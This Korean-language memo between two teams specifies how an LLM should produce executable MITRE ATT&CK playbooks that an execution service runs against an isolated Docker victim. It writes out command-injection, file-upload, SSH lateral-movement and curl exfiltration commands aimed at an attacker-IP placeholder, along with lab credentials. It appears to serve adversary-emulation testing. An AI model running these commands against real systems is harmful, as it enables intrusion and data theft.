# Core Service 팀 요구사항

> **From**: 최동진 (Execution Service)
> **To**: 김가경, 김민석 (Core Service)
> **작성일**: 2026-02-24
> **기한**: Week 8 (3/23) 이전 — E2E 통합 준비

---

## 1. 현재 문제

Core Service의 LLM 출력:

```python
AttackStep(stage="정찰", ttp_id="T1082", description="시스템 정보를 수집한다")
```

Execution Service가 필요한 것:

```yaml
technique: T1082
command: "uname -a && cat /etc/os-release"
target: victim
expected_output: "(?s)Linux.*Ubuntu"
```

**`command` (실행할 셸 명령어)가 없습니다.** `description`만으로는 실행할 수 없습니다.

---

## 2. 요청 사항 (3건)

### 요청 1: LLM이 실행 가능한 Playbook을 생성하도록 변경

LLM 프롬프트를 수정하여, `description` 대신 **실제 실행 가능한 셸 명령어**를 포함한 Playbook YAML을 출력하게 해주세요.

**LLM 출력 형식 (YAML):**

```yaml
scenario: "시나리오 이름"
tests:
  - technique: T1190
    command: "curl -s 'http://{{VICTIM_IP}}/cgi-bin/cmd.sh?cmd=id'"
    target: attacker
    expected_output: "uid=\\d+\\(www-data\\)"

  - technique: T1082
    command: "uname -a && cat /etc/os-release"
    target: victim
    expected_output: "(?s)Linux.*Ubuntu"
```

**각 step 필수 필드:**

| 필드 | 타입 | 필수 | 설명 |
|------|------|------|------|
| `technique` | string | O | MITRE ATT&CK Technique ID (예: `T1190`, `T1082`) |
| `command` | string | O | 실행할 bash 명령어 |
| `target` | string | O | `"victim"` 또는 `"attacker"` — 누가 실행하는지 |
| `expected_output` | string | 권장 | 성공 판정용 정규식 패턴 |
| `execution_mode` | string | 선택 | `"docker"` (기본) 또는 `"vm"` — 생략 시 자동 선택 |

### 요청 2: Execution Service API 호출 코드 구현

LLM이 생성한 Playbook을 우리 API에 POST로 보내주세요.

```python
import requests
import yaml

EXEC_URL = "http://localhost:5001"

# LLM이 생성한 YAML을 파싱
playbook_data = yaml.safe_load(llm_output)

# Execution Service에 실행 요청
response = requests.post(f"{EXEC_URL}/api/execute", json={
    "playbook": playbook_data
})

result = response.json()
print(f"실행 ID: {result['exec_id']}")
print(f"결과: {result['status']}")
for step in result["steps"]:
    print(f"  [{step['technique']}] {step['status']}: {step['output'][:80]}")
```

### 요청 3: Playbook 유효성 검증 추가

LLM 출력이 가끔 형식에 맞지 않을 수 있으므로, API 호출 전에 검증해주세요.

```python
from shared.models import Playbook

try:
    playbook = Playbook(**playbook_data)
    # 유효 → API 호출
except Exception as e:
    # 무효 → LLM 재생성 또는 에러 처리
    print(f"Playbook 형식 오류: {e}")
```

---

## 3. LLM 프롬프트에 포함해야 할 정보

아래 내용을 LLM 시스템 프롬프트 또는 few-shot 예제에 포함해주세요.

### 3a. 템플릿 변수 (IP 하드코딩 금지)

```
{{VICTIM_IP}}          = 피해자 IP (기본: 10.10.0.3)
{{ATTACKER_IP}}        = 공격자 IP (기본: 10.10.0.2)
{{VICTIM_USER}}        = SSH 사용자명 (victim)
{{VICTIM_PASSWORD}}    = SSH 비밀번호 (password123)
{{ROOT_PASSWORD}}      = root 비밀번호 (toor)
{{SUBNET}}             = 내부 네트워크 (10.10.0.0/24)
{{LOOT_DIR}}           = 데이터 수집 경로 (/tmp/loot)
{{SSH_PORT}}           = 22
{{HTTP_PORT}}          = 80
{{FTP_PORT}}           = 21
{{ATTACKER_HTTP_PORT}} = 8080 (C2 수신 서버 포트)
```

### 3b. 사용 가능한 공격 인프라

| 인프라 | 사용법 | 용도 |
|--------|--------|------|
| 명령 인젝션 | `curl -s 'http://{{VICTIM_IP}}/cgi-bin/cmd.sh?cmd=<명령>'` | 초기 접근 (T1190) |
| 파일 업로드 | `curl -X POST http://{{VICTIM_IP}}/cgi-bin/upload.sh --data-binary @<파일>` | 파일 전송 (T1105) |
| C2 수신 서버 | `curl -s -X POST --data-binary @<파일> http://{{ATTACKER_IP}}:{{ATTACKER_HTTP_PORT}}/exfil` | 데이터 유출 (T1041) |
| SSH 접속 | `sshpass -p '{{VICTIM_PASSWORD}}' ssh {{VICTIM_USER}}@{{VICTIM_IP}}` | 횡적 이동 (T1021) |

### 3c. 피해자 환경 (Docker victim 컨테이너)

```
OS:       Ubuntu 22.04
서비스:   SSH(22), Apache(80), vsftpd(21), rsyslogd
계정:     victim:password123, root:toor
sudo:     find, vim (NOPASSWD)
민감파일: /home/victim/confidential/secrets.txt
도구:     curl, wget, nmap, zip, tar, sshpass, python3
```

### 3d. 명령어 작성 규칙

LLM에게 반드시 전달해야 할 규칙:

```
1. IP를 절대 하드코딩하지 마라. 반드시 {{VARIABLE}} 템플릿을 사용하라.
2. 외부 URL을 사용하지 마라 (격리 네트워크, 인터넷 없음).
3. "systemctl" 대신 "service"를 사용하라 (Docker에는 systemd 없음).
4. "|| echo" 또는 "; echo"로 실패를 숨기지 마라.
5. 멱등한 명령어를 작성하라 (여러 번 실행해도 안전).
6. expected_output은 Python 정규식이다 (re.search로 매칭).
7. 멀티라인 매칭이 필요하면 (?s) 플래그를 사용하라.
```

---

## 4. 전체 파이프라인 예시

```
[Core Service]
  1. 사용자가 공격 목표 입력 (예: "웹 서버 침투 후 데이터 유출")
  2. Collector에서 관련 ATT&CK TTP 조회
  3. Generator(LLM)가 Playbook YAML 생성  ← 요청 1
  4. Playbook 유효성 검증                   ← 요청 3
  5. Execution Service API 호출             ← 요청 2
     POST http://localhost:5001/api/execute

[Execution Service]
  6. Playbook 수신
  7. 템플릿 변수 치환 ({{VICTIM_IP}} → 10.10.0.3)
  8. Safety Guard 검사 (위험 명령 차단)
  9. Docker/VM 환경에서 step별 순차 실행
  10. expected_output 정규식 검증
  11. 결과 JSON 반환 + 파일 저장

[Dashboard]
  12. 실행 결과 시각화
```

Core Service의 역할은 **1~5**, Execution Service의 역할은 **6~11**입니다.

---

## 5. API 레퍼런스 (요약)

### 실행 요청

```
POST /api/execute
Content-Type: application/json
```

```json
{
  "playbook": {
    "scenario": "시나리오 이름",
    "tests": [
      {
        "technique": "T1082",
        "command": "uname -a",
        "target": "victim",
        "expected_output": "Linux"
      }
    ]
  }
}
```

### 실행 결과 응답

```json
{
  "exec_id": "a1b2c3d4",
  "scenario": "시나리오 이름",
  "status": "success",
  "started_at": "2026-02-24T12:00:00Z",
  "finished_at": "2026-02-24T12:01:30Z",
  "steps": [
    {
      "technique": "T1082",
      "command": "uname -a",
      "execution_mode": "docker",
      "status": "success",
      "output": "Linux sim-victim 6.6.87...",
      "error": "",
      "duration_seconds": 0.07
    }
  ],
  "total_duration_seconds": 0.07
}
```

### 상태 값

| status | 의미 |
|--------|------|
| `success` | 전체 성공 |
| `failed` | 하나 이상 실패 |
| `blocked` | Safety Guard 차단 |
| `timeout` | 타임아웃 |
| `cancelled` | 사용자 취소 |

### 기타 엔드포인트

| Method | Endpoint | 설명 |
|--------|----------|------|
| `GET` | `/api/status/{exec_id}` | 실행 상태 조회 |
| `DELETE` | `/api/executions/{exec_id}` | 실행 중단 |
| `GET` | `/api/logs/{exec_id}/stream` | SSE 실시간 로그 |
| `GET` | `/health` | 헬스 체크 |

Swagger UI: `http://localhost:5001/docs`

---

## 6. 타임라인

| 시점 | 기대 사항 |
|------|-----------|
| **Week 6 (3/9)** | LLM이 Playbook YAML 형식으로 출력하는 프로토타입 |
| **Week 8 (3/23)** | API 호출 코드 완성, 간단한 시나리오 1개 E2E 동작 확인 |
| **Week 13 (4/27)** | E2E 통합 테스트 시작 |

질문이나 논의할 사항이 있으면 언제든 연락주세요.

---

## 7. 참고 문서

- `docs/core-service-integration-guide.md` — 상세 통합 가이드 (코드 예제, FAQ)
- `docs/playbook-variable-guide.md` — 템플릿 변수 전체 목록 + 작성 규칙
- `docs/git-branching-guide.md` — 브랜치 운영 규칙
